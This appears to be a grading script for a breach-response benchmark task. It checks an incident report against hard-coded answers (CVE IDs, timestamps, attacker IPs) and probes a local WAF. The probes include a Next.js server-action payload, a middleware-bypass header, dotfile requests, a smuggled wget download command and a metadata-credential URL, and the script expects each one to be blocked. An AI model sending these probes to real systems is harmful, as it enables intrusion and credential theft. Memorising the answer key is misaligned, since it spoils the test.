#!/usr/bin/env python3
"""DFIR + Live Nginx WAF + App Remediation verifier for zenpatient-08-live-breach-dfir-waf."""
import json
import re
import subprocess
import sys
from pathlib import Path

import requests

LOG_DIR = Path("/logs/verifier")
LOG_DIR.mkdir(parents=True, exist_ok=True)

BASE = "http://127.0.0.1:8080"
REPORT_PATH = Path("/workspace/incident_report.json")
APP_DIR = Path("/workspace/healthspan-insights")

EXPECTED_MONGO_STREAM_IDS = {
    "5ac37a3adb1140268cf1e4fa3e0b649e",
    "fa467f7d0609452998ba1420cb0aa8e0",
    "d9417098ead34230aaa842b14407ee57",
}
EXPECTED_TOP_IPS = {"172.237.55.180", "91.92.242.102", "45.153.34.212"}


def write_results(values: list[dict]) -> None:
    passed = sum(1 for v in values if v["passed"])
    total = len(values)
    partial_score = round(passed / total, 4) if total else 0.0
    strict_reward = 1.0 if passed == total and total > 0 else 0.0
    payload = {
        "reward": strict_reward,
        "partial_score": partial_score,
        "passed": passed,
        "total": total,
        "values": values,
    }
    (LOG_DIR / "details.json").write_text(json.dumps(payload, indent=2))
    (LOG_DIR / "reward.txt").write_text(f"{strict_reward:.4f}\n")


def parse_semver(ver: str) -> tuple[int, int, int]:
    m = re.search(r"(\d+)\.(\d+)\.(\d+)", str(ver))
    if not m:
        return (0, 0, 0)
    return (int(m.group(1)), int(m.group(2)), int(m.group(3)))


def ensure_waf_up() -> tuple[bool, str]:
    proc = subprocess.run(["/workspace/waf.sh", "start"], capture_output=True, text=True)
    if proc.returncode != 0:
        return False, f"waf.sh start failed: {(proc.stderr or proc.stdout)[:300]}"
    return True, "ok"


def main() -> int:
    values: list[dict] = []

    report = {}
    rep_err = ""
    if REPORT_PATH.exists():
        try:
            report = json.loads(REPORT_PATH.read_text())
        except Exception as exc:
            rep_err = f"invalid json: {exc}"
    else:
        rep_err = "missing /workspace/incident_report.json"

    # 1. dfir_root_cause_and_cve
    vp = report.get("vulnerable_packages") or {}
    vp_str = json.dumps(vp).lower()
    has_next_1524 = "15.2.4" in vp_str and "next" in vp_str
    has_react_1900 = "19.0.0" in vp_str and "react" in vp_str
    cves = {str(c).upper().strip() for c in (report.get("cve_ids") or [])}
    has_cve = bool(cves & {"CVE-2025-55182", "CVE-2025-66478"})
    values.append({
        "key": "dfir_root_cause_and_cve",
        "passed": (not rep_err) and has_next_1524 and has_react_1900 and has_cve,
        "detail": rep_err if rep_err else f"next_1524={has_next_1524}, react_1900={has_react_1900}, cves={sorted(cves)}",
    })

    # 2. dfir_dwell_time_and_mongodb_exposure
    earliest_ts = str(report.get("earliest_rce_utc", ""))
    earliest_stream = str(report.get("earliest_rce_stream", ""))
    mongo_streams = [str(s) for s in (report.get("mongodb_uri_exposed_streams") or [])]
    ts_ok = earliest_ts.startswith("2025-12-05T17:08:57")
    stream_ok = "e8aa0bea7a7145b6966d0073665a236c" in earliest_stream
    found_mongo_ids = {sid for sid in EXPECTED_MONGO_STREAM_IDS if any(sid in s for s in mongo_streams)}
    mongo_ok = (found_mongo_ids == EXPECTED_MONGO_STREAM_IDS) and len(mongo_streams) == 3
    values.append({
        "key": "dfir_dwell_time_and_mongodb_exposure",
        "passed": (not rep_err) and ts_ok and stream_ok and mongo_ok,
        "detail": rep_err if rep_err else f"ts_ok={ts_ok}({earliest_ts}), stream_ok={stream_ok}, mongo_matched={len(found_mongo_ids)}/3(got={len(mongo_streams)})",
    })

    # 3. dfir_feb11_correlation_and_top_iocs
    feb11_stream = str(report.get("feb11_exfil_stream", ""))
    feb11_stream_ok = "d9417098ead34230aaa842b14407ee57" in feb11_stream
    try:
        pb = float(report.get("feb11_23utc_processed_bytes", -1))
    except Exception:
        pb = -1.0
    try:
        rt = float(report.get("feb11_23utc_max_response_time_s", -1))
    except Exception:
        rt = -1.0
    pb_ok = abs(pb - 31779945.0) <= 1.0
    rt_ok = abs(rt - 58.199601) <= 0.1
    top_ips = {str(ip).strip() for ip in (report.get("top_external_ips") or [])}
    ips_ok = EXPECTED_TOP_IPS.issubset(top_ips) and len(top_ips) <= 5
    values.append({
        "key": "dfir_feb11_correlation_and_top_iocs",
        "passed": (not rep_err) and feb11_stream_ok and pb_ok and rt_ok and ips_ok,
        "detail": rep_err if rep_err else f"stream={feb11_stream_ok}, bytes={pb}, max_rt={rt}, top_ips={sorted(top_ips)}",
    })

    # Start live WAF stack and run live HTTP probes
    up, up_msg = ensure_waf_up()
    if not up:
        for k in (
            "waf_blocks_rsc_action_and_middleware_bypass",
            "waf_blocks_dotfile_traversal_and_rce_probes",
            "waf_enforces_api_auth_methods_and_body_limit",
            "waf_security_headers_and_server_tokens",
            "waf_preserves_legitimate_traffic",
        ):
            values.append({"key": k, "passed": False, "detail": up_msg})
    else:
        # 4. waf_blocks_rsc_action_and_middleware_bypass
        r_rsc = requests.post(
            f"{BASE}/",
            headers={"Next-Action": "a1b2c3d4e5f6", "Content-Type": "text/plain;charset=UTF-8"},
            data='["$1:a:a"]',
            timeout=5,
        )
        r_mw = requests.get(
            f"{BASE}/api/insights",
            headers={"Authorization": "Bearer valid-session-token", "X-Middleware-Subrequest": "middleware:middleware"},
            timeout=5,
        )
        ok4 = r_rsc.status_code in (400, 403, 405) and r_mw.status_code in (400, 403)
        values.append({
            "key": "waf_blocks_rsc_action_and_middleware_bypass",
            "passed": ok4,
            "detail": f"next_action={r_rsc.status_code}, mw_subreq={r_mw.status_code}",
        })

        # 5. waf_blocks_dotfile_traversal_and_rce_probes
        r_git = requests.get(f"{BASE}/.git/config", timeout=5)
        r_env = requests.get(f"{BASE}/.env", timeout=5)
        r_cmd = requests.get(f"{BASE}/?cmd=wget+http://172.237.55.180/c", timeout=5)
        r_imds = requests.get(f"{BASE}/?target=http://169.254.170.2/v4/creds", timeout=5)
        ok5 = all(r.status_code in (400, 403, 404) for r in (r_git, r_env, r_cmd, r_imds))
        values.append({
            "key": "waf_blocks_dotfile_traversal_and_rce_probes",
            "passed": ok5,
            "detail": f"git={r_git.status_code}, env={r_env.status_code}, cmd={r_cmd.status_code}, imds={r_imds.status_code}",
        })

        # 6. waf_enforces_api_auth_methods_and_body_limit
        r_unauth_api = requests.get(f"{BASE}/api/insights", timeout=5)
        r_trace = requests.request("TRACE", f"{BASE}/", timeout=5)
        r_del = requests.delete(f"{BASE}/", timeout=5)
        r_big = requests.post(
            f"{BASE}/api/insights",
            headers={"Authorization": "Bearer valid-session-token", "Content-Type": "application/json"},
            data=("A" * (2 * 1024 * 1024 + 65536)),
            timeout=10,
        )
        ok6 = (
            r_unauth_api.status_code in (401, 403)
            and r_trace.status_code in (400, 403, 405)
            and r_del.status_code in (400, 403, 405)
            and r_big.status_code in (413, 403)
        )
        values.append({
            "key": "waf_enforces_api_auth_methods_and_body_limit",
            "passed": ok6,
            "detail": f"unauth_api={r_unauth_api.status_code}, trace={r_trace.status_code}, del={r_del.status_code}, big_body={r_big.status_code}",
        })

        # 7. waf_security_headers_and_server_tokens
        r_home = requests.get(f"{BASE}/", timeout=5)
        hdrs = {k.lower(): v for k, v in r_home.headers.items()}
        nosniff = "nosniff" in hdrs.get("x-content-type-options", "").lower()
        xfo = any(x in hdrs.get("x-frame-options", "").upper() for x in ("DENY", "SAMEORIGIN"))
        csp = bool(hdrs.get("content-security-policy", "").strip())
        srv_hdr = hdrs.get("server", "")
        no_ver_leak = not bool(re.search(r"nginx/\d+\.\d+", srv_hdr, re.I))
        ok7 = r_home.status_code == 200 and nosniff and xfo and csp and no_ver_leak
        values.append({
            "key": "waf_security_headers_and_server_tokens",
            "passed": ok7,
            "detail": f"status={r_home.status_code}, nosniff={nosniff}, xfo={xfo}, csp={csp}, server={srv_hdr!r}",
        })

        # 8. waf_preserves_legitimate_traffic
        r_static = requests.get(f"{BASE}/_next/static/app.js", timeout=5)
        r_health = requests.get(f"{BASE}/api/health", timeout=5)
        r_auth_api = requests.get(
            f"{BASE}/api/insights",
            headers={"Authorization": "Bearer valid-session-token"},
            timeout=5,
        )
        ok8 = (
            r_home.status_code == 200
            and "HealthSpan Insights" in r_home.text
            and r_static.status_code == 200
            and r_health.status_code == 200
            and r_auth_api.status_code == 200
        )
        values.append({
            "key": "waf_preserves_legitimate_traffic",
            "passed": ok8,
            "detail": f"home={r_home.status_code}, static={r_static.status_code}, health={r_health.status_code}, auth_api={r_auth_api.status_code}",
        })

    # 9. app_package_and_dockerfile_hardened
    pkg = json.loads((APP_DIR / "package.json").read_text())
    deps = pkg.get("dependencies") or {}
    next_v = parse_semver(deps.get("next", "0.0.0"))
    react_v = parse_semver(deps.get("react", "0.0.0"))
    rdom_v = parse_semver(deps.get("react-dom", "0.0.0"))
    next_patched = next_v >= (15, 2, 6)
    react_patched = react_v >= (19, 0, 1) and rdom_v >= (19, 0, 1)

    df_txt = (APP_DIR / "Dockerfile").read_text()
    runner_part = df_txt.split("AS runner")[-1] if "AS runner" in df_txt else df_txt
    user_matches = re.findall(r"^\s*USER\s+(\S+)", runner_part, re.MULTILINE)
    non_root_user = any(u.lower() not in ("root", "0", "0:0") for u in user_matches)
    values.append({
        "key": "app_package_and_dockerfile_hardened",
        "passed": next_patched and react_patched and non_root_user,
        "detail": f"next={deps.get('next')}, react={deps.get('react')}, react-dom={deps.get('react-dom')}, runner_users={user_matches}",
    })

    write_results(values)
    return 0


if __name__ == "__main__":
    sys.exit(main())
